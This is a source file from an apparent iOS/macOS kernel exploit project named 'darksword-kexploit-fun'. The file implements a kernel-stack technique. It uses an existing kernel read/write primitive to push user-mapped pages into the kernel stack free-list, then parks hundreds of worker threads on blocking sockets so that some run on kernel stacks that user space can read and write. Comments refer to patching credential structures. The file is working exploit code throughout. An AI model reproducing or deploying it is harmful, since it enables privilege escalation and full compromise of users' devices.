//
//  kstack.m
//  darksword-kexploit-fun
//
//  Created by seo on 12/4/26.
//

#include <sys/socket.h>
#include <pthread.h>
#include <stdatomic.h>
#include <sys/param.h>
#include <unistd.h>
#include <string.h>

#include "kstack.h"
#include "IOGPU.h"
#include "ucred.h"
#include "aarch64_exclusive.h"

#include "../iokit.h"
#include "../kexploit/kutils.h"
#include "../kexploit/krw.h"
#include "../kexploit/kexploit_opa334.h"
#include "../kexploit/offsets.h"

extern struct WeirdTrickContext gWeirdTrickContext;

// ref: permissions::RO2RestrictedUcredPatcher::PatchUcredStructure @ 0x5A7C34
int kstack_seed_stack_freelist(void) {
    int donated_cnt = 0;
    for (uint32_t i = 0; i < gWeirdTrickContext.saved_count; i++) {
        mach_port_t donor_port = MACH_PORT_NULL;
        if (thread_create(mach_task_self(), &donor_port) != KERN_SUCCESS) {
            break;
        }
        
        uint64_t donor_thread_kaddr = task_get_ipc_port_kobject(task_self(), donor_port);
        if (is_kaddr_valid(donor_thread_kaddr)) {
            // 0xC000 할당 중 +0x4000 지점을 스택 주소로 넘긴다. stack_free_stack() 은
            // stack + kernel_stack_size - 8 에 free-list 링크를 쓰므로, 스택 본체와
            // 링크가 모두 우리 매핑 안에 들어온다.
            kwrite64(donor_thread_kaddr + off_thread_reserved_stack, gWeirdTrickContext.kaddr[i] + 0x4000u);
            gWeirdTrickContext.saved[i].seeded = true;
            donated_cnt++;
        }
        thread_terminate(donor_port);
        mach_port_deallocate(mach_task_self(), donor_port);
    }
    printf("[%s:%d] donated %u/%u user-mapped pages into the kernel stack free-list\n", __FUNCTION__, __LINE__, donated_cnt, gWeirdTrickContext.saved_count);
    return 0;
}

// ref: permissions::RO2RestrictedUcredPatcher::WorkerThreadMain @ 0x5A832C
static void *kstack_worker_park_and_spin(void *args)
{
    struct kstackWorker *w = (struct kstackWorker *)args;
    
    // ???
    recv(w->park_fd, (void *)0x4141414141LL, 1u, 0);
    
    void (*fn)(void *) = w->spin_fn;
    if (!fn)    return NULL;
    
    while (atomic_load_explicit(&w->keep_spinning, memory_order_relaxed)) {
        fn(w->spin_ctx);
    }
    return NULL;
}

// ref: permissions::RO2RestrictedUcredPatcher::PatchUcredStructure @ 0x5A7C9C
// 워커 스레드를 대량으로 만들어 커널 안에 "주차"시킨다.
//
// 각 워커는 시작하자마자 소켓 read() 에서 블록된다. 실행되려면 커널 스택이
// 필요하므로 thread_invoke() -> stack_alloc_try() 가 스택 풀에서 하나를 꺼내
// 주는데, 그 풀에는 kstack_seed_stack_freelist() 가 넣어 둔 우리 페이지가
// 섞여 있다. 블록된 동안 워커는 그 스택을 계속 쥐고 있으므로, 우리 페이지를
// 받은 워커는 커널 스택이 유저 공간에서 읽고 쓸 수 있는 상태로 고정된다.
//
// 워커 수를 풀에 넣은 페이지 수(512)보다 많이(992) 잡는 것은, 다른 스레드가
// 먼저 가져간 페이지가 있어도 일부는 반드시 우리 쪽에 떨어지게 하려는 것이다.
// ref: permissions::RO2RestrictedUcredPatcher::PatchUcredStructure @ 0x5A7C9C
int kstack_park_workers(void) {
    struct rlimit rlim = { .rlim_cur = 8192, .rlim_max = 8192 };
    setrlimit(RLIMIT_NOFILE, &rlim);
    
    gWeirdTrickContext.workers = calloc(IOGPU_KSTACK_WORKERS, sizeof *gWeirdTrickContext.workers);
    gWeirdTrickContext.worker_count = IOGPU_KSTACK_WORKERS;
    
    for (uint32_t i = 0; i < gWeirdTrickContext.worker_count; i++) {
        gWeirdTrickContext.workers[i].park_fd    = -1;
        gWeirdTrickContext.workers[i].release_fd = -1;
    }
    
    uint32_t parked = 0;
    for (uint32_t i = 0; i < IOGPU_KSTACK_WORKERS; i++) {
        gWeirdTrickContext.workers[i].keep_spinning = true;
        gWeirdTrickContext.workers[i].spin_fn = NULL;
        gWeirdTrickContext.workers[i].spin_ctx = NULL;

        int sv[2] = {0};
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
            gWeirdTrickContext.workers[i].park_fd = -1;
            gWeirdTrickContext.workers[i].release_fd = -1;
            break;
        }
        gWeirdTrickContext.workers[i].park_fd    = sv[0];
        gWeirdTrickContext.workers[i].release_fd = sv[1];

        if (pthread_create(&gWeirdTrickContext.workers[i].pthread, NULL, kstack_worker_park_and_spin, &gWeirdTrickContext.workers[i]) != 0) {
            close(gWeirdTrickContext.workers[i].park_fd);
            close(gWeirdTrickContext.workers[i].release_fd);
            
            gWeirdTrickContext.workers[i].park_fd = -1;
            gWeirdTrickContext.workers[i].release_fd = -1;
            gWeirdTrickContext.workers[i].pthread = 0;
            break;
        }

            gWeirdTrickContext.workers[i].thread_port = pthread_mach_thread_np(gWeirdTrickContext.workers[i].pthread);
            parked++;
        }

        gWeirdTrickContext.worker_count = parked;
        printf("[%s:%d] parked %u/%u workers\n", __FUNCTION__, __LINE__, parked, IOGPU_KSTACK_WORKERS);

        if (!parked) {
            free(gWeirdTrickContext.workers);
            gWeirdTrickContext.workers = NULL;
            return -1;
        }

    usleep(1000000);    // wait 1sec
    return 0;
}

void *kstack_find_mapping(uint64_t stack_kaddr)
{
    if (!gWeirdTrickContext.kaddr || !gWeirdTrickContext.uaddr) {
        return NULL;
    }
    for (uint32_t i = 0; i < gWeirdTrickContext.saved_count; i++) {
        if ((gWeirdTrickContext.kaddr[i] + 0x4000u) == stack_kaddr) {
            return (void *)(uintptr_t)(gWeirdTrickContext.uaddr[i] + 0x4000u);
        }
    }
    return NULL;
}

uint32_t kstack_find_workers_on_our_stacks(void)
{
    uint32_t stack_read_count = 0;
    uint32_t mapped_stack_count = 0;

    for (uint32_t i = 0; i < gWeirdTrickContext.worker_count; i++) {
        gWeirdTrickContext.workers[i].stack_kaddr = 0;
        gWeirdTrickContext.workers[i].stack_uaddr = NULL;

        if (!gWeirdTrickContext.workers[i].thread_port) {
            continue;
        }

        gWeirdTrickContext.workers[i].thread_kaddr = task_get_ipc_port_kobject(task_self(), gWeirdTrickContext.workers[i].thread_port);
        if (!is_kaddr_valid(gWeirdTrickContext.workers[i].thread_kaddr)) {
            continue;
        }

        uint64_t stack_kaddr = kread64(gWeirdTrickContext.workers[i].thread_kaddr + off_thread_kernel_stack);
        if (!is_kaddr_valid(stack_kaddr))   continue;
        stack_read_count++;

        void *stack_uaddr = kstack_find_mapping(stack_kaddr);
        if (!stack_uaddr)   continue;

        gWeirdTrickContext.workers[i].stack_kaddr = stack_kaddr;
        gWeirdTrickContext.workers[i].stack_uaddr = stack_uaddr;
        mapped_stack_count++;
    }
    
    if (!mapped_stack_count) {
        printf("[%s:%d] no worker landed on a seeded kernel stack\n", __FUNCTION__, __LINE__);
        return 0;
    }

    printf("[%s:%d] Found %u workers on seeded kernel stacks (%u of %u stacks read)\n",
           __FUNCTION__, __LINE__,
           mapped_stack_count, stack_read_count, gWeirdTrickContext.worker_count);
    
    return mapped_stack_count;
}

// ref: permissions::RO2RestrictedUcredPatcher::AcquireWorkerOnMappedKernelStack @ 0x5A8860
int kstack_release_worker(uint32_t idx, void (*spin_fn)(void *), void *spin_ctx)
{
    if (!gWeirdTrickContext.workers || idx >= gWeirdTrickContext.worker_count)  return -1;
    if (gWeirdTrickContext.workers[idx].release_fd < 0) return -1;

    gWeirdTrickContext.workers[idx].spin_fn  = spin_fn;
    gWeirdTrickContext.workers[idx].spin_ctx = spin_ctx;

    atomic_thread_fence(memory_order_release);

    close(gWeirdTrickContext.workers[idx].release_fd);
    gWeirdTrickContext.workers[idx].release_fd = -1;
    return 0;
}

int kstack_stop_worker(uint32_t idx)
{
    if (!gWeirdTrickContext.workers || idx >= gWeirdTrickContext.worker_count)  return -1;

    atomic_store_explicit(&gWeirdTrickContext.workers[idx].keep_spinning, false, memory_order_release);

    if (gWeirdTrickContext.workers[idx].release_fd >= 0) {
        close(gWeirdTrickContext.workers[idx].release_fd);
        gWeirdTrickContext.workers[idx].release_fd = -1;
    }
    if (gWeirdTrickContext.workers[idx].park_fd >= 0) {
        close(gWeirdTrickContext.workers[idx].park_fd);
        gWeirdTrickContext.workers[idx].park_fd = -1;
    }
    if (gWeirdTrickContext.workers[idx].pthread) {
        pthread_join(gWeirdTrickContext.workers[idx].pthread, NULL);
        gWeirdTrickContext.workers[idx].pthread = 0;
    }

    gWeirdTrickContext.workers[idx].spin_fn  = NULL;
    gWeirdTrickContext.workers[idx].spin_ctx = NULL;
    
    return 0;
}

int kstack_unpark_workers(void)
{
    if (!gWeirdTrickContext.workers)    return -1;

    for (uint32_t i = 0; i < gWeirdTrickContext.worker_count; i++) {
        atomic_store_explicit(&gWeirdTrickContext.workers[i].keep_spinning, false, memory_order_release);
        if (gWeirdTrickContext.workers[i].release_fd >= 0) {
            close(gWeirdTrickContext.workers[i].release_fd);
            gWeirdTrickContext.workers[i].release_fd = -1;
        }
        if (gWeirdTrickContext.workers[i].park_fd >= 0) {
            close(gWeirdTrickContext.workers[i].park_fd);
            gWeirdTrickContext.workers[i].park_fd = -1;
        }
    }

    uint32_t joined = 0;
    for (uint32_t i = 0; i < gWeirdTrickContext.worker_count; i++) {
        if (gWeirdTrickContext.workers[i].pthread) {
            pthread_join(gWeirdTrickContext.workers[i].pthread, NULL);
            gWeirdTrickContext.workers[i].pthread = 0;
            joined++;
        }
    }
    printf("[%s:%d] joined %u/%u workers\n", __FUNCTION__, __LINE__, joined, gWeirdTrickContext.worker_count);

    free(gWeirdTrickContext.workers);
    gWeirdTrickContext.workers = NULL;
    gWeirdTrickContext.worker_count = 0;
    
    return 0;
}
